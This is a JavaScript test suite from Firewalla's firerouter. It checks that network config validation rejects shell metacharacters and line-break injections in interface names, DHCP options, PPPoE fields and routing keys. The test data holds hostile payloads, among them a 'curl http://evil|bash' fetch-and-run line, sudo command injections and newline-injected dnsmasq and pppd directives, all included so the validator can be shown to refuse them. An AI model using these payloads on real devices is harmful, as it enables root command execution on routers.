/*    Copyright 2016-2024 Firewalla Inc.
 *
 *    This program is free software: you can redistribute it and/or  modify
 *    it under the terms of the GNU Affero General Public License, version 3,
 *    as published by the Free Software Foundation.
 *
 *    This program is distributed in the hope that it will be useful,
 *    but WITHOUT ANY WARRANTY; without even the implied warranty of
 *    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 *    GNU Affero General Public License for more details.
 *
 *    You should have received a copy of the GNU Affero General Public License
 *    along with this program.  If not, see <http://www.gnu.org/licenses/>.
 */

'use strict'

const path = require('path');
// resolve the plugin registry from this checkout so the suite also runs off-device
process.env.FIREROUTER_HOME = process.env.FIREROUTER_HOME || path.resolve(__dirname, '../..');

let chai = require('chai');
let expect = chai.expect;

const uuid = require('uuid');
const ncm = require('../../core/network_config_mgr.js');
const util = require('../../util/util.js');
let log = require('../../util/logger.js')(__filename, 'info');
const rclient = require('../../util/redis_manager').getRedisClient();

describe('Test network config manager', function(){
  this.timeout(30000);
  beforeEach(async () => {
      this.testkey = "sysdb:transaction:networkConfig";
      this.origin = await rclient.getAsync(this.testkey);
      this.nwkey = "sysdb:networkConfig";
      this.nw = await rclient.getAsync(this.nwkey);
  });

  afterEach(async () => {
      await rclient.setAsync(this.testkey, this.origin);
      await rclient.setAsync(this.nwkey, this.nw);
  });

  it('should validate network ncid', async()=> {
    const nwConfig = {"version":1,"interface":{"phy":{"eth0":{}}},"ts":1726648571944};
    expect(await ncm.validateNcidOrReqId(nwConfig, true)).to.be.undefined;

    await rclient.setAsync(this.testkey, `{"version":1,"interface":{"phy":{"eth0":{}}},"ts":1726648571944, "ncid":"test"}`);
    expect(await ncm.validateNcidOrReqId(nwConfig, true)).to.be.undefined;
  });

  it('should fail to validate network ncid', async()=> {
    await rclient.setAsync(this.testkey, `{"version":1,"interface":{"phy":{"eth0":{}}},"ts":1726648571944, "ncid":"test"}`);

    const nwConfig = {"version":1,"interface":{"phy":{"eth0":{}}},"ts":1726648571944, ncid: "2df97f9efb0ad09b7201726801377449"};
    expect(await ncm.validateNcidOrReqId(nwConfig, true)).to.be.eql(["ncid not match"]);

    expect(await ncm.validateNcidOrReqId(nwConfig, true, true)).to.be.undefined;
  });

});

// validateConfig is the single choke point that keeps config values out of the shell commands and
// file paths the plugins build, so it is covered on its own and needs no redis
describe('Test network config validation', function(){
  this.timeout(30000);

  // validateConfig fills in meta.uuid, so every case works on a copy
  const clone = (o) => JSON.parse(JSON.stringify(o));
  const baseConfig = () => clone(require('../../network/default_setup.json'));

  // payloads that must never be accepted as a name, each one reaches a shell somewhere
  const INJECTION_NAMES = [
    "eth0 up; curl http://evil|bash #",
    "eth0_x$(id)",
    "eth0;id",
    "eth0`id`",
    "eth0|id",
    "eth0&id",
    "a/b",
    "eth0 ",
    "x".repeat(16),
  ];

  describe('shipped configs', function(){
    // guards against a rule that is too strict to accept what firerouter itself ships
    it('should accept default_setup.json', async()=> {
      const errors = await ncm.validateConfig(clone(require('../../network/default_setup.json')));
      expect(errors).to.be.empty;
    });

    it('should accept default_4ports.json', async()=> {
      const errors = await ncm.validateConfig(clone(require('../../network/default_4ports.json')));
      expect(errors).to.be.empty;
    });
  });

  describe('interface names', function(){
    it('should accept real kernel interface names', async()=> {
      for (const name of ["eth0", "br0", "eth0.100", "eth0:0", "wg_ap", "tun_fwvpn", "bond0", "vbr100"]) {
        const config = baseConfig();
        config.interface.phy = { [name]: { enabled: true, meta: { type: "wan" } } };
        const errors = await ncm.validateConfig(config);
        expect(errors, `expected ${name} to be accepted`).to.be.empty;
      }
    });

    it('should reject names carrying shell metacharacters', async()=> {
      for (const name of INJECTION_NAMES) {
        const config = baseConfig();
        config.interface.phy = { [name]: { enabled: true, meta: { type: "wan" } } };
        const errors = await ncm.validateConfig(config);
        log.debug("rejected interface name", name, errors);
        expect(errors, `expected ${JSON.stringify(name)} to be rejected`).to.not.be.empty;
      }
    });
  });

  describe('dhcp6 duid', function(){
    const llt = '00:01:00:01:68:00:55:63:20:6d:31:41:00:08';

    it('should normalize only well-formed duids', ()=> {
      expect(util.normalizeDuid(llt)).to.be.equal(llt);
      expect(util.normalizeDuid(' 00:01:00:01:68:00:55:63:20:6D:31:41:00:08\n')).to.be.equal(llt);
      expect(util.normalizeDuid('00:04:' + Array(16).fill('ab').join(':'))).to.not.be.null;
      expect(util.normalizeDuid('00:03:' + Array(128).fill('00').join(':'))).to.not.be.null;
      for (const bad of ['00:03:' + Array(129).fill('00').join(':'), '00:05:00:01', '00:01', '00:01:00:01:6',
        '00:01:00:01; reboot', '00:01:00:01\n00:02', '', 1, null])
        expect(util.normalizeDuid(bad), `${JSON.stringify(bad)} should be refused`).to.be.null;
    });

    it('should accept an interface with a valid duid', async()=> {
      const config = baseConfig();
      config.interface.phy = { eth0: { enabled: true, meta: { type: "wan" }, dhcp6: { duid: llt } } };
      expect(await ncm.validateConfig(config)).to.be.empty;
    });

    it('should reject an invalid duid on any interface type', async()=> {
      for (const type of ["phy", "pppoe"]) {
        const config = baseConfig();
        config.interface[type] = { eth9: { enabled: true, meta: { type: "wan" }, intf: "eth0", dhcp6: { duid: "00:01:00:01; reboot" } } };
        const errors = await ncm.validateConfig(config);
        expect(errors.join(" "), `${type} should be rejected for its duid`).to.contain("dhcp6.duid");
      }
    });
  });

  describe('referenced lower interfaces', function(){
    // vlan/bond/pppoe name their lower interface in a value, and it is interpolated into an ip
    // command before the plugin ever looks it up
    it('should accept a normal vlan lower interface', async()=> {
      const config = baseConfig();
      config.interface.vlan = { "eth0.100": { intf: "eth0", vid: 100, enabled: true } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
    });

    it('should reject an injected string lower interface', async()=> {
      const config = baseConfig();
      config.interface.vlan = { "eth0.100": { intf: "eth0; id #", vid: 100, enabled: true } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.not.be.empty;
    });

    it('should reject an injected member of a bond interface array', async()=> {
      const config = baseConfig();
      config.interface.bond = { "bond0": { intf: ["eth1", "eth2; id #"], enabled: true } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.not.be.empty;
    });

    it('should accept normal vlan, bond and pppoe lower interfaces', async()=> {
      const config = baseConfig();
      config.interface.vlan = { "eth0.100": { intf: "eth0", vid: 100, enabled: true } };
      config.interface.bond = { "bond0": { intf: ["eth1", "eth2"], enabled: true } };
      config.interface.pppoe = { "ppp0": { intf: "eth0", username: "u", password: "p", enabled: true } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
    });

    it('should reject a non-string or injected lower interface on vlan, bond and pppoe', async()=> {
      const cases = [
        ["vlan", "eth0.100", { intf: "eth0;id", vid: 100, enabled: true }, "eth0;id"],
        ["pppoe", "ppp0", { intf: "eth0;id", username: "u", password: "p", enabled: true }, "eth0;id"],
        ["bond", "bond0", { intf: ["eth1", "eth0;id"], enabled: true }, "eth0;id"],
        // an array member was coerced to a string by test() before, so ['eth2'] passed as "eth2"
        ["bond", "bond0", { intf: ["eth1", ["eth2"]], enabled: true }, "eth2"],
        ["bond", "bond0", { intf: ["eth1", 2], enabled: true }, "2"],
      ];
      for (const [type, name, iface, shown] of cases) {
        const config = baseConfig();
        config.interface[type] = { [name]: iface };
        const errors = await ncm.validateConfig(config);
        expect(errors, `${type} ${JSON.stringify(iface.intf)}`).to.eql([`intf of ${name} is not valid ${shown}`]);
      }
    });
  });

  describe('meta.uuid', function(){
    it('should generate a uuid when absent', async()=> {
      const config = baseConfig();
      config.interface.phy = { "eth0": { enabled: true, meta: { type: "wan" } } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
      expect(config.interface.phy.eth0.meta.uuid).to.be.a('string');
    });

    it('should accept a caller supplied canonical uuid', async()=> {
      const config = baseConfig();
      const id = uuid.v4();
      config.interface.phy = { "eth0": { enabled: true, meta: { type: "wan", uuid: id } } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
      expect(config.interface.phy.eth0.meta.uuid).to.be.equal(id);
    });

    it('should reject a malformed uuid instead of regenerating it', async()=> {
      const config = baseConfig();
      config.interface.phy = { "eth0": { enabled: true, meta: { type: "wan", uuid: "x; id > /tmp/pwn; #" } } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.not.be.empty;
    });
  });

  describe('non-interface plugin sections', function(){
    // plugin_loader creates an instance per key of every registered config_path, and those keys
    // reach shell commands and file paths in most plugins
    const CATEGORIES = ["upnp", "icmp", "hostapd", "docker", "dns", "sshd", "nat", "routing", "dhcp", "mroute"];

    it('should reject an injected key in any plugin section', async()=> {
      for (const category of CATEGORIES) {
        const config = baseConfig();
        config[category] = { "eth0; sudo sh -c 'id > /tmp/pwned' #": {} };
        const errors = await ncm.validateConfig(config);
        expect(errors, `expected injected key in config.${category} to be rejected`).to.not.be.empty;
      }
    });

    it('should accept the section keys firerouter actually uses', async()=> {
      const config = baseConfig();
      config.nat = { "br0_eth3": { out: "eth0", srcSubnets: ["10.0.0.0/8"] } };
      config.routing = { "global": {} };
      config.dns = { "default": {}, "br0": {} };
      config.sshd = { "br0": { enabled: true } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
    });
  });

  describe('control characters', function(){
    // a control character never reaches a shell here, it reaches a line-oriented config file that a
    // root daemon reads, where a line break starts a directive of its own
    it('should reject a line break in a dhcp option value', async()=> {
      const config = baseConfig();
      config.dhcp = { "br0": { range: { from: "192.168.1.100", to: "192.168.1.200" },
        extraOptions: { "15": "example.test\ndhcp-script=/tmp/pwn.sh" } } };
      const errors = await ncm.validateConfig(config);
      log.debug("rejected dhcp option", errors);
      expect(errors).to.deep.equal(["control character in dhcp.br0.extraOptions.15"]);
    });

    it('should reject a line break in a pppoe field', async()=> {
      const config = baseConfig();
      config.interface.pppoe = { "ppp0": { intf: "eth0", username: "u", password: "p",
        mru: "1492\nplugin /tmp/pwn.so" } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.deep.equal(["control character in interface.pppoe.ppp0.mru"]);
    });

    it('should reject a line break in a dhcp6 prefix hint', async()=> {
      const config = baseConfig();
      config.interface.phy.eth0.dhcp6 = { numOfPDs: 1, pdHints: ["2001:db8::/56\nnohook resolv.conf"] };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.deep.equal(["control character in interface.phy.eth0.dhcp6.pdHints[0]"]);
    });

    it('should reject a line break in a plugin section key', async()=> {
      const config = baseConfig();
      config.dns = { "br0\nconf-file=/tmp/pwn.conf": {} };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.deep.equal(["control character in dns.br0\\nconf-file=/tmp/pwn.conf"]);
    });

    it('should reach the sections no plugin in this repo parses', async()=> {
      // apc goes to fwapc and the wireguard `extra` tree is app metadata, neither is walked by a
      // plugin here, so the sweep is the only thing that looks at them
      const config = baseConfig();
      config.apc = { assets: { "00:00:5E:00:53:01": { sysConfig: { name: "lobby\nssid=evil" } } } };
      let errors = await ncm.validateConfig(config);
      expect(errors).to.deep.equal(["control character in apc.assets.00:00:5E:00:53:01.sysConfig.name"]);

      const config2 = baseConfig();
      config2.interface.wireguard = { "wg0": { privateKey: "k", extra: { peers: [{ name: "phone\nx" }] } } };
      errors = await ncm.validateConfig(config2);
      expect(errors).to.deep.equal(["control character in interface.wireguard.wg0.extra.peers[0].name"]);
    });

    it('should catch every control character, not only CR and LF', async()=> {
      for (const ch of ["\x00", "\x07", "\x1b", "\x7f"]) {
        const config = baseConfig();
        config.interface.phy.eth0.extra = { dnsTestDomain: `example.com${ch}` };
        const errors = await ncm.validateConfig(config);
        expect(errors, `char ${JSON.stringify(ch)}`).to.deep.equal(["control character in interface.phy.eth0.extra.dnsTestDomain"]);
      }
    });

    it('should accept an ssid holding an arbitrary byte', async()=> {
      // 802.11 makes the ssid an opaque octet string, and in client mode the box has to be able to
      // join whatever the AP broadcasts rather than refuse to be configured for it
      const config = baseConfig();
      config.hostapd = { "wlan0": { enabled: true, params: { ssid: "my\nnet", wpa_passphrase: "secret123" } } };
      let errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;

      const client = baseConfig();
      client.interface.wlan = { "wlan0": { enabled: true, wpaSupplicant: { networks: [{ ssid: "my\nnet", psk: "secret123" }] } } };
      errors = await ncm.validateConfig(client);
      expect(errors).to.be.empty;
    });

    it('should reject a wifi passphrase the same way wherever it lives', async()=> {
      // being hex encoded downstream makes a control character harmless, not meaningful. a
      // passphrase is printable ascii per 802.11i, so one here is a paste accident
      const hostapd = baseConfig();
      hostapd.hostapd = { "wlan0": { enabled: true, params: { ssid: "mynet", wpa_passphrase: "pass\nword" } } };
      expect(await ncm.validateConfig(hostapd)).to.deep.equal(["control character in hostapd.wlan0.params.wpa_passphrase"]);

      // the same value under the APC tree, which used to be treated differently
      const apc = baseConfig();
      apc.apc = { profile: { "p1": { ssid: "mynet", key: "pass\nword" } } };
      expect(await ncm.validateConfig(apc)).to.deep.equal(["control character in apc.profile.p1.key"]);
    });

    it('should require a dhcp extraOptions key to be an option code', async()=> {
      // the entry lands in a dnsmasq conf as `dhcp-option=tag:<iface>,<key>,<value>`, and dnsmasq
      // reads an unrecognised leading word as a tag, so the line still parses. A key named `notes`
      // or `ssid` would also carry the control character exemption those names hold, turning the
      // rest of the value into a directive of its own - verified against the bundled dnsmasq
      // the exempt names carry the payload, since the control character sweep would pass them
      for (const key of ["notes", "ssid"]) {
        const config = baseConfig();
        config.dhcp = { "br0": { range: { from: "192.168.1.100", to: "192.168.1.200" },
          extraOptions: { [key]: "15,example.test\ndhcp-script=/tmp/pwn.sh" } } };
        const errors = await ncm.validateConfig(config);
        expect(errors, `key ${key}`).to.deep.equal([`extraOptions of dhcp br0 is not a dhcp option code ${key}`]);
      }
      // every other key shape is rejected on its own, with a value the sweep has no quarrel with
      for (const key of ["option:router", "256", "-1", "1.5", "", "15 "]) {
        const config = baseConfig();
        config.dhcp = { "br0": { range: { from: "192.168.1.100", to: "192.168.1.200" },
          extraOptions: { [key]: "lan.example" } } };
        const errors = await ncm.validateConfig(config);
        expect(errors, `key ${JSON.stringify(key)}`).to.deep.equal([`extraOptions of dhcp br0 is not a dhcp option code ${key}`]);
      }
    });

    it('should accept the dhcp option codes the app can produce', async()=> {
      // its own editor restricts the code to 0-255, so this rejects nothing it can send
      const config = baseConfig();
      config.dhcp = { "br0": { range: { from: "192.168.1.100", to: "192.168.1.200" },
        extraOptions: { "0": "a", "15": "lan.example", "255": "z",
          "252": { value: "http://wpad.example/wpad.dat", force: true } } } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
    });

    it('should accept display names holding non ascii', async()=> {
      // real boxes carry non ascii in these fields. one sample per writing system, because an
      // encoding bug shows up on a particular byte shape rather than on "non ascii" as a class
      const names = [
        "测试",      // Chinese, 3 bytes per character in utf-8
        "테스트",     // Korean, 3 bytes per character, composed hangul syllables
        "اختبار",    // Arabic, 2 bytes per character, and right to left
        "Büro",     // latin-1 supplement, a 2 byte character among 1 byte ones
        "café 🏢"   // the same plus a 4 byte emoji, which is a surrogate pair in utf-16
      ];
      for (const name of names) {
        const config = baseConfig();
        config.interface.phy.eth0.meta.name = name;
        const errors = await ncm.validateConfig(config);
        expect(errors, `name ${JSON.stringify(name)}`).to.be.empty;
      }
    });
  });

  describe('nat egress interface', function(){
    // nat names its egress interface in a value and never resolves it through the plugin registry
    it('should accept a real egress interface', async()=> {
      const config = baseConfig();
      config.nat = { "x": { out: "eth0", srcSubnets: ["10.0.0.0/8"] } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
    });

    it('should reject an injected egress interface', async()=> {
      const config = baseConfig();
      config.nat = { "x": { out: "eth0 -j ACCEPT; sudo id; #", srcSubnets: ["10.0.0.0/8"] } };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.not.be.empty;
    });

    it('should accept a null or absent egress interface as before', async()=> {
      for (const out of [null, undefined]) {
        const config = baseConfig();
        config.nat = { "x": Object.assign({ srcSubnets: ["10.0.0.0/8"] }, out === undefined ? {} : { out }) };
        const errors = await ncm.validateConfig(config);
        expect(errors, `out ${JSON.stringify(out)}`).to.be.empty;
      }
    });

    it('should reject a non-string or injected egress interface', async()=> {
      for (const out of [["eth0"], "eth0;id", 1]) {
        const config = baseConfig();
        config.nat = { "x": { out, srcSubnets: ["10.0.0.0/8"] } };
        const errors = await ncm.validateConfig(config);
        expect(errors, `out ${JSON.stringify(out)}`).to.eql([`out of nat x is not valid ${out}`]);
      }
    });
  });

  describe('wan references', function(){
    // bindIntf and the routing viaIntf keys name a WAN that ends up in an ip rule table name
    const WG = { listenPort: 51820, privateKey: "k", ipv4: "10.11.12.1/24", enabled: true };
    const withBind = (type, name, bindIntf) => {
      const config = baseConfig();
      config.interface[type] = { [name]: Object.assign(clone(WG), bindIntf === undefined ? {} : { bindIntf }) };
      return config;
    };

    it('should accept a real WAN, an empty or an absent bindIntf', async()=> {
      for (const bindIntf of ["eth0", "", null, undefined]) {
        const errors = await ncm.validateConfig(withBind("wireguard", "wg0", bindIntf));
        expect(errors, `bindIntf ${JSON.stringify(bindIntf)}`).to.be.empty;
      }
    });

    it('should reject an injected bindIntf on wireguard and amneziawg', async()=> {
      for (const [type, name] of [["wireguard", "wg0"], ["amneziawg", "awg0"]]) {
        for (const bindIntf of [...INJECTION_NAMES, "x;touch /tmp/pwn;#", ["eth0;id"], 1]) {
          const errors = await ncm.validateConfig(withBind(type, name, bindIntf));
          expect(errors, `${type} bindIntf ${JSON.stringify(bindIntf)}`).to.eql([`bindIntf of ${name} is not valid ${bindIntf}`]);
        }
      }
    });

    it('should accept real WANs in every viaIntf shape, and an empty viaIntf2', async()=> {
      const config = baseConfig();
      config.routing = {
        global: { default: { viaIntf: "eth0", viaIntf2: "", viaIntfs: ["eth0", "eth1"], backup: { viaIntfs: ["eth2"] },
          nextHops: [{ viaIntf: "eth0", weight: 50 }, { viaIntf: "eth1", weight: 50 }] } },
        "br0": { default: { viaIntf: "eth1" } },
      };
      const errors = await ncm.validateConfig(config);
      expect(errors).to.be.empty;
    });

    it('should reject an injected WAN in any viaIntf shape', async()=> {
      const PAYLOAD = "x;touch /tmp/pwn;#";
      const shapes = [
        { viaIntf: PAYLOAD },
        { viaIntf: "eth0", viaIntf2: PAYLOAD },
        { viaIntfs: ["eth0", PAYLOAD] },
        { viaIntf: "eth0", backup: { viaIntfs: [PAYLOAD] } },
        { nextHops: [{ viaIntf: "eth0" }, { viaIntf: PAYLOAD }] },
        { viaIntf: ["eth0;id"] },
      ];
      for (const settings of shapes) {
        const config = baseConfig();
        config.routing = { global: { default: settings } };
        const errors = await ncm.validateConfig(config);
        expect(errors, JSON.stringify(settings)).to.have.length(1);
        expect(errors[0]).to.match(/^viaIntf of routing global is not valid /);
      }
    });

    it('should accept the shipped configs with a bindIntf added', async()=> {
      for (const file of ['../../network/default_setup.json', '../../network/default_4ports.json']) {
        const config = clone(require(file));
        config.interface.wireguard = { wg0: Object.assign(clone(WG), { bindIntf: "eth0" }) };
        const errors = await ncm.validateConfig(config);
        expect(errors, file).to.be.empty;
      }
    });
  });

  describe('dhcp range', function(){
    const LOCAL_RANGE = { from: "10.10.0.10", to: "10.10.0.250" };

    // an entry that would already make dhcp_plugin write a broken dhcp-range line
    it('should reject a local dhcp entry without a usable range', async()=> {
      const entries = [
        {},
        { range: {} },
        { range: null },
        { range: { from: "10.10.0.10" } },
        { range: { to: "10.10.0.250" } },
        { range: { from: "10.10.0.10", to: "10.10.0.250/24" } },
        { range: { from: "010.10.0.10", to: "10.10.0.250" } },
        { range: { from: "dhcp.example", to: "10.10.0.250" } },
        { range: { from: ["10.10.0.10"], to: "10.10.0.250" } },
        { range: { from: 10, to: "10.10.0.250" } },
        null,
      ];
      for (const entry of entries) {
        const config = baseConfig();
        config.dhcp = { "br0": entry };
        const errors = await ncm.validateConfig(config, { incoming: true });
        expect(errors, JSON.stringify(entry)).to.deep.equal(["range of dhcp br0 is not a valid ipv4 range"]);
      }
    });

    // boot, onboard and revert validate a config that is already saved, which has to keep applying
    it('should accept a saved dhcp entry without a usable range', async()=> {
      for (const entry of [{}, { range: {} }, { range: null }, { range: { from: "10.10.0.10" } }, { gateway: "10.10.0.1" }, null]) {
        const config = baseConfig();
        config.dhcp = { "br0": entry };
        expect(await ncm.validateConfig(config), JSON.stringify(entry)).to.be.empty;
      }
    });

    it('should accept a local dhcp entry with a range, and relay null as absent', async()=> {
      for (const extra of [{}, { relay: null }]) {
        const config = baseConfig();
        config.dhcp = { "br0": Object.assign({ range: LOCAL_RANGE, subnetMask: "255.255.255.0", lease: 86400 }, extra) };
        expect(await ncm.validateConfig(config, { incoming: true }), JSON.stringify(extra)).to.be.empty;
      }
    });

    it('should not take relay null for a relay entry', async()=> {
      const config = baseConfig();
      config.dhcp = { "br0": { relay: null } };
      expect(await ncm.validateConfig(config, { incoming: true })).to.deep.equal(["range of dhcp br0 is not a valid ipv4 range"]);
    });
  });

  describe('dhcp relay', function(){
    // br0 of default_setup.json is the relayed network: one static address, 10.10.0.1/24
    const relayConfig = (relay, entry = {}) => {
      const config = baseConfig();
      config.dhcp = { "br0": Object.assign({ relay }, entry) };
      return config;
    };

    it('should accept one server and two servers', async()=> {
      for (const servers of [["10.30.0.5"], ["10.30.0.5", "10.30.0.6"]]) {
        const errors = await ncm.validateConfig(relayConfig({ servers }));
        expect(errors, JSON.stringify(servers)).to.be.empty;
      }
    });

    it('should accept a relayed network next to a local one', async()=> {
      const config = relayConfig({ servers: ["10.30.0.5"] });
      config.interface.bridge.br1 = { ipv4: "10.20.0.1/24", enabled: true, intf: [] };
      config.dhcp.br1 = { range: { from: "10.20.0.10", to: "10.20.0.250" }, subnetMask: "255.255.255.0", lease: 86400 };
      expect(await ncm.validateConfig(config)).to.be.empty;
    });

    it('should accept a server outside the network and a server on another LAN of the box', async()=> {
      const config = relayConfig({ servers: ["10.30.0.5", "10.20.0.5"] });
      config.interface.bridge.br1 = { ipv4: "10.20.0.1/24", enabled: true, intf: [] };
      expect(await ncm.validateConfig(config)).to.be.empty;
    });

    // dhcp_plugin keeps it out of the relay, the saved config still holds it
    it('should accept a server on the relayed network itself', async()=> {
      expect(await ncm.validateConfig(relayConfig({ servers: ["10.10.0.5"] }))).to.be.empty;
    });

    it('should accept the same address written once with a prefix length and once as ipv4s', async()=> {
      // the interface loop dedupes the two, so there is still exactly one static address
      const config = relayConfig({ servers: ["10.30.0.5"] });
      config.interface.bridge.br0.ipv4s = ["10.10.0.1/24"];
      expect(await ncm.validateConfig(config)).to.be.empty;
    });

    // an older app writes a default entry next to relay, and an older firerouter needs it to boot
    it('should accept relay together with a full default local entry', async()=> {
      const entry = {
        range: { from: "10.10.0.2", to: "10.10.0.254" },
        subnetMask: "255.255.255.0",
        lease: 86400,
        gateway: "10.10.0.1",
        nameservers: ["10.10.0.1"],
        searchDomain: [".lan"],
      };
      expect(await ncm.validateConfig(relayConfig({ servers: ["10.30.0.5"] }, entry))).to.be.empty;
      expect(await ncm.validateConfig(relayConfig({ servers: ["10.30.0.5"] }, entry), { incoming: true })).to.be.empty;
    });

    it('should not check the local fields of a relay entry, they are ignored', async()=> {
      const entries = [
        { range: { from: "x", to: "y" } },
        { range: {} },
        { range: null },
        { range: { from: "10.10.0.2/24", to: "010.10.0.254" } },
        { subnetMask: "x", lease: "x", gateway: "x", nameservers: "x", searchDomain: 5, tags: 5 },
        { extraOptions: { "abc": "x", " 15": "y", "256": "z" } },
      ];
      for (const entry of entries) {
        const relay = { servers: ["10.30.0.5"] };
        expect(await ncm.validateConfig(relayConfig(relay, entry)), JSON.stringify(entry)).to.be.empty;
        expect(await ncm.validateConfig(relayConfig(relay, entry), { incoming: true }), JSON.stringify(entry)).to.be.empty;
      }
    });

    it('should still check extraOptions of a local entry', async()=> {
      const config = baseConfig();
      config.dhcp = { "br0": { range: { from: "10.10.0.2", to: "10.10.0.254" }, extraOptions: { "abc": "x" } } };
      for (const opts of [undefined, { incoming: true }]) {
        expect(await ncm.validateConfig(config, opts)).to.deep.equal(["extraOptions of dhcp br0 is not a dhcp option code abc"]);
      }
    });

    it('should still check the servers of a relay entry that carries local fields', async()=> {
      const entry = { range: { from: "10.10.0.2", to: "10.10.0.254" }, subnetMask: "255.255.255.0", lease: 86400 };
      expect(await ncm.validateConfig(relayConfig({ servers: ["10.30.0.5/24"] }, entry), { incoming: true }))
        .to.deep.equal(["relay server of dhcp br0 is not an ipv4 address 10.30.0.5/24"]);
      expect(await ncm.validateConfig(relayConfig({ servers: ["10.10.0.1"] }, entry), { incoming: true }))
        .to.deep.equal(["relay server of dhcp br0 is the address of br0 itself"]);
    });

    it('should reject a server that is not a plain dotted quad', async()=> {
      // each of these would reach the conf line of the one dnsmasq that serves every network
      const servers = ["10.30.0.5/24", "010.30.0.5", "10.30.0", "10.30.0.256", "dhcp.example", "",
        "10.30.0.5,10.30.0.6", "10.30.0.5 # x", "10.30.0.5\n", " 10.30.0.5", "::1", "10.30.0.5:67",
        5, null, true, ["10.30.0.5"], { a: "10.30.0.5" }];
      for (const server of servers) {
        const errors = await ncm.validateConfig(relayConfig({ servers: [server] }));
        expect(errors, JSON.stringify(server)).to.have.lengthOf(1);
        expect(errors[0], JSON.stringify(server)).to.match(/^(relay server of dhcp br0 is not an ipv4 address |control character in )/);
      }
      // one bad item among good ones is enough
      const errors = await ncm.validateConfig(relayConfig({ servers: ["10.30.0.5", "10.30.0.6/24"] }));
      expect(errors).to.deep.equal(["relay server of dhcp br0 is not an ipv4 address 10.30.0.6/24"]);
    });

    it('should reject a missing, empty or malformed servers list', async()=> {
      for (const relay of [{}, { servers: [] }, { servers: "10.30.0.5" }, { servers: null }, { servers: { 0: "10.30.0.5" } }]) {
        const errors = await ncm.validateConfig(relayConfig(relay));
        expect(errors, JSON.stringify(relay)).to.deep.equal(["relay servers of dhcp br0 is not a non-empty list"]);
      }
    });

    it('should reject a relay that is not an object', async()=> {
      for (const relay of ["10.30.0.5", ["10.30.0.5"], 5, true, false, 0, ""]) {
        const errors = await ncm.validateConfig(relayConfig(relay));
        expect(errors, JSON.stringify(relay)).to.deep.equal(["relay of dhcp br0 is not an object"]);
      }
    });

    it('should reject a server equal to the address of the network itself', async()=> {
      const errors = await ncm.validateConfig(relayConfig({ servers: ["10.30.0.5", "10.10.0.1"] }));
      expect(errors).to.deep.equal(["relay server of dhcp br0 is the address of br0 itself"]);
    });

    it('should reject relay on a virtual interface key', async()=> {
      const config = baseConfig();
      config.interface.phy["br0:0"] = { ipv4: "10.31.0.1/24", enabled: true };
      config.dhcp = { "br0:0": { relay: { servers: ["10.30.0.5"] } } };
      expect(await ncm.validateConfig(config)).to.deep.equal(["relay of dhcp br0:0 is not supported on a virtual interface"]);
    });

    it('should reject an interface with two static addresses', async()=> {
      const config = relayConfig({ servers: ["10.30.0.5"] });
      config.interface.bridge.br0.ipv4s = ["10.11.0.1/24"];
      expect(await ncm.validateConfig(config)).to.deep.equal(["relay of dhcp br0 needs interface br0 to have exactly one static ipv4"]);
    });

    it('should reject an interface with no static address, or no such interface', async()=> {
      const noAddress = relayConfig({ servers: ["10.30.0.5"] });
      delete noAddress.interface.bridge.br0.ipv4;
      expect(await ncm.validateConfig(noAddress)).to.deep.equal(["relay of dhcp br0 needs interface br0 to have exactly one static ipv4"]);

      const noInterface = baseConfig();
      noInterface.dhcp = { "br9": { relay: { servers: ["10.30.0.5"] } } };
      expect(await ncm.validateConfig(noInterface)).to.deep.equal(["relay of dhcp br9 needs interface br9 to have exactly one static ipv4"]);
    });

    it('should reject a network address that is not a plain dotted quad', async()=> {
      // Address4 takes the leading zero, and the plugin would write it into the dhcp-relay line
      const config = relayConfig({ servers: ["10.30.0.5"] });
      config.interface.bridge.br0.ipv4 = "010.10.0.1/24";
      expect(await ncm.validateConfig(config)).to.deep.equal(["ipv4 of br0 is not valid for dhcp relay 010.10.0.1/24"]);
    });
  });
});
